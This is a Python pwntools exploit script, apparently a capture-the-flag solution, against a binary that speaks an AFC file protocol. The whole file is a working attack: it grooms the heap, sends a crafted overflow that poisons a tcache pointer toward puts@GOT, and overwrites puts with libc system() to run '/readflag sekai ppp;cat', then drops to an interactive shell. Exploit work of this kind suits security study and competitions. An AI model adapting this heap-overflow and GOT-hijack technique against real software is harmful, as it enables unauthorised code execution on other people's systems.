#!/usr/bin/env python3
from pwn import *
import os
import struct

context.arch = "amd64"
context.log_level = os.getenv("LOG", "info")

HOST = os.getenv("HOST", "127.0.0.1")
PORT = int(os.getenv("PORT", "5000"))

AFC_MAGIC = b"CFA6LPAA"
HDR = 40

AFC_OP_STATUS = 1
AFC_OP_DATA = 2

PUTS_GOT = 0x4040a8
FAKE_PUTS_TARGET = PUTS_GOT - 8      # 0x4040a0, 16-byte aligned
DREQ = 0xf0                          # malloc request -> chunk 0x100

def p64u(x):
    return struct.pack("<Q", x)

def u64u(x):
    return struct.unpack("<Q", x)[0]

def recv_afc_request(io):
    """
    Sync to AFC_MAGIC because stdout may contain text/prompt before the binary packet.
    Client request header:
        magic, entire_length, this_length, packet_num, operation
    """
    data = io.recvuntil(AFC_MAGIC, drop=False)
    if not data.endswith(AFC_MAGIC):
        raise RuntimeError("failed to sync AFC magic")

    rest = io.recvn(32)
    hdr = AFC_MAGIC + rest
    magic, entire, this_len, pkt, op = struct.unpack("<8sQQQQ", hdr)

    if magic != AFC_MAGIC:
        raise RuntimeError(f"bad AFC magic: {magic!r}")

    body_len = entire - HDR
    body = io.recvn(body_len) if body_len else b""

    log.info(f"AFC request: pkt={pkt} op={op:#x} entire={entire:#x} this={this_len:#x} body_len={len(body):#x}")
    return pkt, op, body

def send_afc_response(io, pkt, op, data, entire_len=None, this_len=None):
    """
    entire_len/this_len are data lengths excluding the 40-byte AFC header.
    """
    if entire_len is None:
        entire_len = len(data)
    if this_len is None:
        this_len = len(data)

    hdr = struct.pack(
        "<8sQQQQ",
        AFC_MAGIC,
        HDR + entire_len,
        HDR + this_len,
        pkt,
        op,
    )
    io.send(hdr + data)
    log.info(f"AFC response: pkt={pkt} op={op:#x} entire_data={entire_len:#x} this_data={this_len:#x} sent={len(data):#x}")

def do_afc_cmd(io, cmd, resp_op, resp_data, entire_len=None, this_len=None, wait_prompt=True):
    log.info(f"cmd: {cmd!r}")
    io.sendline(cmd)
    pkt, op, body = recv_afc_request(io)
    send_afc_response(io, pkt, resp_op, resp_data, entire_len, this_len)
    if wait_prompt:
        out = io.recvuntil(b"afc> ", timeout=3)
        log.info(f"after cmd output: {out!r}")
        return out

def main():
    system_s = os.getenv("SYSTEM")
    if not system_s:
        log.error("Set SYSTEM to absolute libc system() address, e.g. SYSTEM=0x7ffff7e22290")
        return

    system_addr = int(system_s, 16)
    sys_bytes = p64u(system_addr).rstrip(b"\x00")

    if b"\x00" in sys_bytes:
        log.error(f"system address has an internal NUL byte: {p64u(system_addr).hex()}")
        return

    if len(sys_bytes) > 6:
        log.warning(f"system pointer non-zero prefix length is {len(sys_bytes)}; still trying")

    log.info(f"system = {system_addr:#x}, bytes={sys_bytes.hex()}")
    log.info(f"puts@got = {PUTS_GOT:#x}, fake target = {FAKE_PUTS_TARGET:#x}")

    io = remote(HOST, PORT)

    # Initial banner.
    io.recvuntil(b"afc> ")

    # ----------------------------------------------------------------------
    # 1) Groom:
    #    D = malloc(0xf0) -> chunk 0x100
    #    L = malloc(0x10) -> chunk 0x20, physically after D
    #    S = strdup("")   -> chunk 0x20
    #
    #    Free order leaves tcache[0x20] = L -> S.
    # ----------------------------------------------------------------------
    groom_data = b"\x00" + b"A" * (DREQ - 1)
    do_afc_cmd(
        io,
        b"ls /",
        AFC_OP_DATA,
        groom_data,
        entire_len=len(groom_data),
        this_len=len(groom_data),
        wait_prompt=True,
    )

    # ----------------------------------------------------------------------
    # 2) Poison:
    #    malloc(0xf0) returns D.
    #    Overflow into L tcache fd:
    #        L->fd = puts@GOT - 8
    #
    #    Response is STATUS success, so first qword must be 0.
    # ----------------------------------------------------------------------
    overflow = b""
    overflow += p64u(0)                              # AFC status == success
    overflow += b"B" * (DREQ - 8)                   # fill D user area
    overflow += p64u(0)                              # next chunk prev_size
    overflow += p64u(0x21)                           # next chunk size: 0x20 | PREV_INUSE
    overflow += p64u(FAKE_PUTS_TARGET)               # poisoned L->fd

    assert len(overflow) == 0x108

    do_afc_cmd(
        io,
        b"mkdir /x",
        AFC_OP_STATUS,
        overflow,
        entire_len=DREQ,
        this_len=len(overflow),
        wait_prompt=True,
    )

    # ----------------------------------------------------------------------
    # 3) Trigger:
    #
    # make_strings_list(data):
    #   list malloc: 3 nulls => malloc(8 * 4) => chunk 0x30, does NOT touch 0x20 bin.
    #
    #   strdup(token0) size 0x20 -> returns real chunk L.
    #   strdup(token1) size 0x20 -> returns fake chunk 0x4040a0.
    #
    # token1 writes:
    #   0x4040a0: junk for afc_file_write@GOT
    #   0x4040a8: system address prefix + terminating NUL
    #
    # Then print_names():
    #   puts(list[0]) becomes system("/readflag sekai ppp;cat")
    # ----------------------------------------------------------------------
    cmd = b"/readflag sekai ppp;cat"
    assert len(cmd) + 1 <= 0x18       # keep strdup(cmd) in 0x20 tcache bin

    patch_puts = b"JUNKJUNK" + sys_bytes
    assert len(patch_puts) + 1 <= 0x18

    trigger_data = cmd + b"\x00" + patch_puts + b"\x00" + b"\x00"

    # Must have exactly 3 NULs so list malloc is chunk 0x30.
    assert trigger_data.count(b"\x00") == 3
    assert len(trigger_data) > 0x18   # data malloc itself should not consume 0x20

    log.info(f"trigger_data len={len(trigger_data):#x}")

    io.sendline(b"ls /")
    pkt, op, body = recv_afc_request(io)
    send_afc_response(
        io,
        pkt,
        AFC_OP_DATA,
        trigger_data,
        entire_len=len(trigger_data),
        this_len=len(trigger_data),
    )

    io.interactive()

if __name__ == "__main__":
    main()